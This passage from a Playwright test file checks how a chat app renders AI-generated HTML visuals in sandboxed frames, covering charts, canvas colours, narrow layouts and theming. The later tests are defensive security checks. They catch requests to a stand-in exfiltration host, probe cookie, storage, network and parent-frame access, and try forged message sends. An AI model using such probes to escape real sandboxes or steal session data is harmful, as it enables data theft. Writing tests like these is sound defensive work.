      await releaseMockLlmGate(gate);
    }
  }
);

visualTest(
  "a chart on a time scale draws with the date adapter from a public CDN",
  async ({ chatPage, sessionId }) => {
    await chatPage.goto(sessionId);
    await askForVisual(
      chatPage,
      "time_chart",
      '<div style="position: relative; height: 200px"><canvas id="c"></canvas></div><p id="scale"></p>' +
        '<script src="https://cdn.jsdelivr.net/npm/chart.js@4"></script>' +
        '<script src="https://cdn.jsdelivr.net/npm/chartjs-adapter-date-fns@3/dist/chartjs-adapter-date-fns.bundle.min.js"></script>' +
        "<script>const chart = new Chart(document.getElementById('c'), { type: 'line', data: { datasets: [{ data: [{ x: '2026-01-01', y: 1 }, { x: '2026-02-01', y: 3 }] }] }, options: { scales: { x: { type: 'time', time: { unit: 'month' } } } } });" +
        "document.getElementById('scale').textContent = chart.scales.x.type + ' ' + chart.scales.x.ticks.length;</script>"
    );
    const visual = new ChatVisual(chatPage.aiMessage(0));
    await expect(visual.frameText("#scale")).toHaveText(/^time [1-9]/);
  }
);

// Canvas pixels in light-dark() and in a tone's variable, a chart straight
// in a card, and a pressed button.
const CANVAS_WIDGET = `<div class="tone-3" id="toned"><canvas id="tone" width="10" height="10"></canvas></div>
<canvas id="scheme" width="10" height="10"></canvas>
<div class="card"><h3>Bare</h3><canvas id="bare"></canvas></div>
<button id="pressed" aria-pressed="true">On</button><button id="plain">Off</button>
<p id="result"></p>
<script src="/widget-libs/chart.js"></script>
<script>
  const pixel = (id, colour) => {
    const ctx = document.getElementById(id).getContext("2d");
    ctx.fillStyle = "#000000";
    ctx.fillStyle = colour;
    ctx.fillRect(0, 0, 10, 10);
    return Array.from(ctx.getImageData(5, 5, 1, 1).data.slice(0, 3)).join(",");
  };
  onyx.applyChartTheme(Chart);
  new Chart(document.getElementById("bare"), { type: "bar", data: { labels: ["A", "B"], datasets: [{ data: [1, 2] }] } });
  document.getElementById("result").textContent = JSON.stringify({
    tone: pixel("tone", "var(--tone-fill)"),
    scheme: pixel("scheme", "light-dark(#ff0000, #0000ff)"),
  });
</script>`;

visualTest(
  "a canvas paints tones and light-dark(), a bare chart keeps its height, and a pressed button shows it",
  async ({ chatPage, sessionId }) => {
    await chatPage.goto(sessionId);
    await askForVisual(chatPage, "canvas", CANVAS_WIDGET);
    const visual = new ChatVisual(chatPage.aiMessage(0));
    await expect(visual.frameText("#result")).not.toBeEmpty();
    const result = JSON.parse(
      (await visual.frameText("#result").textContent())!
    ) as { tone: string; scheme: string };
    // The page is light: light-dark() takes its first colour.
    expect(result.scheme).toBe("255,0,0");
    // A tone's fill, which is undefined at the root and painted black there.
    expect(result.tone).not.toBe("0,0,0");
    const height = await visual
      .frameText("#bare")
      .evaluate((canvas) => canvas.getBoundingClientRect().height);
    expect(height).toBeGreaterThan(200);
    expect(height).toBeLessThan(320);
    const ring = (id: string) =>
      visual
        .frameText(id)
        .evaluate((button) => getComputedStyle(button).boxShadow);
    expect(await ring("#pressed")).toContain("inset");
    expect(await ring("#plain")).not.toContain("inset");
  }
);

visualTest(
  "a sectioned form card insets its header like its sections",
  async ({ chatPage, sessionId }) => {
    await chatPage.goto(sessionId);
    await askForVisual(
      chatPage,
      "sectioned",
      '<div class="card"><h3 id="title">Chart preferences</h3><div class="label">Pick a type.</div>' +
        '<section class="question"><h4 id="question">Type</h4></section>' +
        '<div class="actions"><button>Skip</button><button class="primary">Send</button></div></div>'
    );
    const visual = new ChatVisual(chatPage.aiMessage(0));
    await expect(visual.iframe).toHaveAttribute("data-ready", "true");
    const left = (selector: string) =>
      visual
        .frameText(selector)
        .evaluate((element) =>
          Math.round(element.getBoundingClientRect().left)
        );
    expect(await left("#title")).toBe(await left("#question"));
    expect(await left("#title")).toBeGreaterThan((await left(".card")) + 8);
  }
);

// A narrow column, as in the extension's side panel: a slider row, a table
// wider than the column, and a chart of twelve months with its table view.
const NARROW_WIDGET = `<label class="slider-row"><span>Loan amount</span><input id="amount" type="range"><output>$400,000</output></label>
<table id="wide"><tr><th>Region</th><th>Q1 revenue</th><th>Q2 revenue</th><th>Q3 revenue</th><th>Q4 revenue</th><th>Year total</th></tr>
<tr><td>North America</td><td>$1,240,000</td><td>$1,310,000</td><td>$1,405,000</td><td>$1,520,000</td><td>$5,475,000</td></tr></table>
<div class="card"><h3>Monthly signups</h3><div class="chart"><canvas id="c"></canvas></div></div>
<script src="/widget-libs/chart.js"></script>
<script>
  onyx.applyChartTheme(Chart);
  const months = ["Jan","Feb","Mar","Apr","May","Jun","Jul","Aug","Sep","Oct","Nov","Dec"];
  new Chart(document.getElementById("c"), { type: "line", data: { labels: months, datasets: [{ label: "Signups", data: months.map((_, i) => 40 + i) }] } });
</script>`;

visualTest(
  "a visual in a narrow column keeps a readable size and scrolls sideways",
  async ({ chatPage, page, sessionId }) => {
    await page.setViewportSize({ width: 400, height: 900 });
    await chatPage.goto(sessionId);
    await askForVisual(
      chatPage,
      "narrow_diagram",
      '<svg viewBox="0 0 680 120"><g class="node" id="a"><rect x="20" y="30" width="160" height="56"/><text id="name">Browser</text></g><g class="node" id="b"><rect x="500" y="30" width="160" height="56"/><text>API</text></g></svg>'
    );
    const diagram = new ChatVisual(chatPage.aiMessage(0));
    await expect(diagram.iframe).toHaveAttribute("data-ready", "true");
    expect((await diagram.iframe.boundingBox())!.width).toBeLessThan(480);
    // The 14px name at the drawing's shown scale stays at least 11px, and
    // the drawing scrolls sideways.
    await expect
      .poll(() =>
        diagram.drawing.evaluate((svg) => {
          const scale =
            svg.getBoundingClientRect().width /
            (svg as SVGSVGElement).viewBox.baseVal.width;
          const name = svg.querySelector("#name")!;
          return {
            readable: parseFloat(getComputedStyle(name).fontSize) * scale >= 11,
            scrolls: document.body.scrollWidth > document.body.clientWidth,
          };
        })
      )
      .toEqual({ readable: true, scrolls: true });

    await askForVisual(chatPage, "narrow_tools", NARROW_WIDGET);
    const visual = new ChatVisual(
      chatPage.messageRows.filter({
        has: page.locator('iframe[title="narrow_tools"]'),
      })
    );
    await expect(visual.iframe).toHaveAttribute("data-ready", "true");
    const track = await visual
      .frameText("#amount")
      .evaluate((input) => input.getBoundingClientRect().width);
    expect(track).toBeGreaterThanOrEqual(200);
    await expect
      .poll(() =>
        visual.frameText("#wide").evaluate((table) => ({
          scrolls: table.scrollWidth > table.clientWidth,
          overflow: getComputedStyle(table).overflowX,
        }))
      )
      .toEqual({ scrolls: true, overflow: "auto" });
    // The table view of twelve months takes the chart's box and scrolls in
    // it, so the card keeps its height.
    const card = visual.frameText(".card");
    const cardHeight = () =>
      card.evaluate((element) => element.getBoundingClientRect().height);
    const chartHeight = await cardHeight();
    await visual.showTable();
    await expect
      .poll(() =>
        visual.frameText(".onyx-chart-table").evaluate((view) => {
          const box = view.parentElement!.getBoundingClientRect();
          const own = view.getBoundingClientRect();
          return {
            fills: own.top === box.top && own.height === box.height,
            scrolls: view.scrollHeight > view.clientHeight,
          };
        })
      )
      .toEqual({ fills: true, scrolls: true });
    await expect.poll(cardHeight).toBe(chartHeight);
  }
);

visualTest(
  "a chart that loads Chart.js from a public CDN draws with the frame's copy",
  async ({ chatPage, sessionId }) => {
    await chatPage.goto(sessionId);
    await askForVisual(
      chatPage,
      "cdn_chart",
      '<div style="position: relative; height: 200px"><canvas id="c"></canvas></div>' +
        '<p id="library"></p>' +
        '<script src="https://cdnjs.cloudflare.com/ajax/libs/Chart.js/4.4.1/chart.umd.js"></script>' +
        "<script>new Chart(document.getElementById('c'), { type: 'bar', data: { labels: ['A'], datasets: [{ data: [1] }] } });" +
        "document.getElementById('library').textContent = 'Chart.js ' + Chart.version;</script>"
    );
    const visual = new ChatVisual(chatPage.aiMessage(0));
    await expect(visual.frameText("#library")).toHaveText(/^Chart\.js 4\./);
  }
);

visualTest(
  "an outline icon class draws its glyph",
  async ({ chatPage, sessionId }) => {
    await chatPage.goto(sessionId);
    await askForVisual(
      chatPage,
      "icons",
      '<p><i class="ti ti-home" id="icon" style="font-size: 24px"></i> Home</p>'
    );
    const visual = new ChatVisual(chatPage.aiMessage(0));
    await expect(visual.iframe).toHaveAttribute("data-ready", "true");
    const icon = visual.frameText("#icon");
    await expect(icon).toBeAttached();
    await expect
      .poll(() =>
        icon.evaluate(async (icon) => {
          await document.fonts.ready;
          return {
            glyph: getComputedStyle(icon, "::before").content !== "none",
            font: Array.from(document.fonts).some(
              (face) =>
                face.family.includes("tabler") && face.status === "loaded"
            ),
            width: icon.getBoundingClientRect().width > 10,
          };
        })
      )
      .toEqual({ glyph: true, font: true, width: true });
  }
);

visualTest(
  "a theme switch re-themes a visual without reloading it",
  async ({ chatPage, page, sessionId }) => {
    await ChatVisual.followSystemTheme(page);
    await page.emulateMedia({ colorScheme: "light" });
    await chatPage.goto(sessionId);
    await askForVisual(chatPage, "counter", COUNTER_WIDGET);
    const visual = new ChatVisual(chatPage.aiMessage(0));
    await expect(visual.frameText("#mode")).toHaveText("light");
    await visual.clickInFrame("Add");
    await visual.clickInFrame("Add");
    await expect(visual.frameText("#count")).toHaveText("2");

    await page.emulateMedia({ colorScheme: "dark" });
    await expect(visual.frameText("#mode")).toHaveText("dark");
    // The same document: its state survived.
    await expect(visual.frameText("#count")).toHaveText("2");
  }
);

visualTest(
  "a visual cannot reach the network, the session or the chat page",
  async ({ chatPage, page, sessionId }) => {
    const leaked: string[] = [];
    await page.context().route(
      (url) => url.hostname === EXFIL_HOST,
      async (route) => {
        leaked.push(route.request().url());
        await route.fulfill({ status: 200, body: "" });
      }
    );
    const dialogs: string[] = [];
    page.on("dialog", (dialog) => {
      dialogs.push(dialog.message());
      void dialog.dismiss();
    });
    await chatPage.goto(sessionId);
    await askForVisual(chatPage, "probes", PROBE_WIDGET);
    const visual = new ChatVisual(chatPage.aiMessage(0));

    await expect(visual.frameText("#probe-network")).toHaveText(
      "network: done"
    );
    for (const [probe, outcome] of [
      ["cookie", "threw"],
      ["storage", "threw"],
      ["parent", "threw"],
      ["rtc", "undefined"],
      ["open", "null"],
      ["fetch", "blocked"],
      ["xhr", "blocked"],
      ["socket", "blocked"],
      ["image", "blocked"],
    ]) {
      await expect(visual.frameText(`#probe-${probe}`)).toHaveText(
        `${probe}: ${outcome}`
      );
    }
    expect(leaked).toEqual([]);
    expect(dialogs).toEqual([]);
    await expect(page).toHaveURL(new RegExp(`chatId=${sessionId}`));
  }
);

visualTest(
  "a page that the frame navigates to is removed and cannot speak for the visual",
  async ({ chatPage, page, sessionId }) => {
    await page.context().route(
      (url) => url.hostname === EXFIL_HOST,
      async (route) => {
        // The held request: never answered.
        if (route.request().url().endsWith("/hang")) return;
        await route.fulfill({
          status: 200,
          contentType: "text/html",
          body: FORGING_PAGE,
        });
      }
    );
    const sends: string[] = [];
    page.on("request", (request) => {
      if (
        request.method() === "POST" &&
        request.url().includes("/api/chat/send-chat-message")
      )
        sends.push(request.url());
    });
    await chatPage.goto(sessionId);
    await askForVisual(chatPage, "leaving", NAVIGATING_WIDGET);
    const visual = new ChatVisual(chatPage.aiMessage(0));
    await visual.expectRemoved();
    // Only the question that asked for the visual.
    expect(sends).toHaveLength(1);
    await expect(chatPage.humanMessage(1)).toHaveCount(0);
  }
);

visualTest(
  "a click in a visual sends its message once; nothing else sends",
  async ({ chatPage, page, sessionId }) => {
    const sends: string[] = [];
    // A message sends at once, or waits in the queue while the answer
    // before it still streams.
    page.on("request", (request) => {
      if (
        request.method() === "POST" &&
        /\/api\/chat\/(send-chat-message|chat-session\/[^/]+\/pending-messages)/.test(
          request.url()
        )
      )
        sends.push(request.url());
    });
    await chatPage.goto(sessionId);
    await askForVisual(chatPage, "trip_planner", PROMPT_WIDGET);
    const visual = new ChatVisual(chatPage.aiMessage(0));
    await expect(visual.frameButton("Plan it")).toBeVisible();
    const sentBefore = sends.length;

    // The visual's own request at load, without a click, sent nothing;
    // neither do forged requests from the page and from another frame.
    await visual.clickInFrame("Focus");
    await visual.forgePromptFromPage("Forged by the page");
    await visual.forgePromptFromOtherFrame("Forged by a frame");
    expect(sends.length).toBe(sentBefore);

    // The user's own draft stays in the composer.
    await chatPage.inputBar.fill("My own draft");
    await visual.clickInFrame("Plan it");
    await expect(chatPage.humanMessage(1)).toContainText("Budget: $2,000");
    await expect.poll(() => sends.length).toBe(sentBefore + 1);
    await expect(chatPage.humanMessage(1)).not.toContainText("Sent without");
    // The timer took the focus back after the click, without a user action.
    await expect(visual.frameText("#timer")).toHaveText("tried");
    expect(sends.length).toBe(sentBefore + 1);
    await expect(chatPage.humanMessage(2)).toHaveCount(0);
    await expect(chatPage.inputBar.textbox).toHaveText("My own draft");

    await chatPage.openSharedView();
    const shared = new ChatVisual(page.locator("body"));
    await expect(shared.frameButton("Plan it")).toBeVisible();
    const sharedBefore = sends.length;
    await shared.clickInFrame("Plan it");
    await expect(shared.card).toBeVisible();
    expect(sends.length).toBe(sharedBefore);
  }
);

test("a click in a visual in the extension's chat sends its message", async ({
  chatPage,
  page,
}) => {
  await page.goto("/nrf");
  await askForVisual(chatPage, "trip_planner", PROMPT_WIDGET);
  const visual = new ChatVisual(chatPage.aiMessage(0));
  await visual.clickInFrame("Plan it");
  await expect(chatPage.humanMessage(1)).toContainText("Budget: $2,000");
});
